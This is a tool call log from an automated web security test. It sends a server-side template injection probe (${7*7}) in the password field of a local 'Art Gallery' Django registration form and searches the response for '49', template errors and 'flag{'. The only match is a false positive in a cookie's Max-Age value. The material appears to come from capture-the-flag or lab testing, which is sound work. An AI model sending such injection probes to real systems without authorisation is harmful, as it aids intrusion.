# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-2-2
- **Identifier**: ssti_reg_pass_dollar_erb
- **Call ID**: 3ELK6rKlOBo9CPT9wgIvJshLnX5

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
headers: 'Cookie: csrftoken=28riKaIYmZS944mHRVXUWTaoQZdyaf6l'
https: auto
keyword: "49"
method: POST
post-params: csrfmiddlewaretoken=WFh7mF3LRSkk7J5rkrH9rNHG3VcfkhPNODyfWFBz3H2j1DhY1cuTdwHUJKfDkmLY&name=testuser&password=${7*7}
redirect-times: 0
regexp-match: 49|\$\{7\*7\}|<%=7\*7%>|TemplateSyntaxError|UndefinedError|Traceback|RuntimeError|flag\{
show-request: "no"
timeout: 10
url: http://127.0.0.1:32790/accounts/register/step1/
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: URL (POST http://127.0.0.1:32790/accounts/register/step1/)
[info] request packet (439 bytes):
POST /accounts/register/step1/ HTTP/1.1
Host: 127.0.0.1:32790
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Cookie: csrftoken=28riKaIYmZS944mHRVXUWTaoQZdyaf6l
Content-Type: application/x-www-form-urlencoded
Content-Length: 122

csrfmiddlewaretoken=WFh7mF3LRSkk7J5rkrH9rNHG3VcfkhPNODyfWFBz3H2j1DhY1cuTdwHUJKfDkmLY&name=testuser&password=%24%7B7%2A7%7D
[info] remote 127.0.0.1:32790 is open
[info] dns: 296ns, connect: 222.182µs, server: 7.912292ms, total: 8.549299ms
[info] response: HTTP/1.1 200 OK (body size: 2266)
[info] response packet [size:2699] saved to /home/djx/yakit-projects/temp/http-response-252692940.txt
[info] response packet (2699 bytes):
HTTP/1.1 200 OK
Date: Thu, 28 May 2026 07:10:37 GMT
Server: WSGIServer/0.2 CPython/3.9.2
Content-Type: text/html; charset=utf-8
X-Frame-Options: DENY
Vary: Cookie
X-Content-Type-Options: nosniff
Referrer-Policy: same-origin
Cross-Origin-Opener-Policy: same-origin
Set-Cookie:  csrftoken=28riKaIYmZS944mHRVXUWTaoQZdyaf6l; expires=Thu, 27 May 2027 07:10:37 GMT; Max-Age=31449600; Path=/; SameSite=Lax
Content-Length: 2266

<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>Register - Step 1</title>
    <!-- Bootstrap CSS -->
    <link href="/static/css/bootstrap.min.css" rel="stylesheet">
    <style>
        input {
          width: 100%;
        }
        .gallery {
            display: grid;
            grid-template-columns: repeat(3, 1fr);
            gap: 20px;
            margin-top: 20px;
        }
        .gallery-item {
            border: 1px solid #ccc;
            padding: 10px;
            text-align: center;
        }
        .gallery-item img {
            max-width: 100%;
            height: auto;
        }
    </style>
    
    
</head>
<body>
        
    
<nav class="navbar navbar-dark bg-dark">
    <a class="navbar-brand" href="#">Art Gallery</a>
    <button class="navbar-toggler" type="button" data-toggle="collapse" data-target="#navbarsExample01" aria-controls="navbarsExample01" aria-expanded="false" aria-label="Toggle navigation">
    <span class="navbar-toggler-icon"></span>
    </button>
</nav>
<div class="container mt-5">
    <div class="row justify-content-center">
        <div class="col-md-6">
            <h2>Step 1: Enter your Name</h2>
            <form method="post">
                <input type="hidden" name="csrfmiddlewaretoken" value="Cx9zOA6tsuVYxr7kb1gzLykU1yYK8WucuvqHoAEhEjDXrljRSM3jxhk8Hn1881qn">
                <div class="form-group">
                    <label for="id_name">Name:</label>
                    <input type="text" name="name" value="testuser" maxlength="100" required id="id_name">
                </div>
                <div class="form-group">
                    <label for="id_password">Password:</label>
                    <input type="password" name="password" minlength="10" required id="id_password">
                </div>
                <button type="submit" class="btn btn-primary btn-block">Next</button>
            </form>
        </div>
    </div>
</div>


    <!-- Bootstrap JS and dependencies -->
    <script src="/static/js/jquery-3.5.1.slim.min.js"></script>
    <script src="/static/js/popper.min.js"></script>
    <script src="/static/js/bootstrap.min.js"></script>
</body>
</html>

[info] searching keyword pattern: 49
[info] keyword match:
   7 | X-Content-Type-Options: nosniff
   8 | Referrer-Policy: same-origin
   9 | Cross-Origin-Opener-Policy: same-origin
  10 > Set-Cookie:  csrftoken=28riKaIYmZS944mHRVXUWTaoQZdyaf6l; expires=Thu, 27 May 2027 07:10:37 GMT; Max-Age=31449600; Path=/; SameSite=Lax
                                                                                                                   ^~~                        
  11 | Content-Length: 2266
  12 | 
  13 | <!DOCTYPE html>

[info] searching regexp pattern: 49|\$\{7\*7\}|<%=7\*7%>|TemplateSyntaxError|UndefinedError|Traceback|RuntimeError|flag\{
[info] regexp match:
   7 | X-Content-Type-Options: nosniff
   8 | Referrer-Policy: same-origin
   9 | Cross-Origin-Opener-Policy: same-origin
  10 > Set-Cookie:  csrftoken=28riKaIYmZS944mHRVXUWTaoQZdyaf6l; expires=Thu, 27 May 2027 07:10:37 GMT; Max-Age=31449600; Path=/; SameSite=Lax
                                                                                                                   ^~~                        
  11 | Content-Length: 2266
  12 | 
  13 | <!DOCTYPE html>

``````````

## STDERR

(empty)
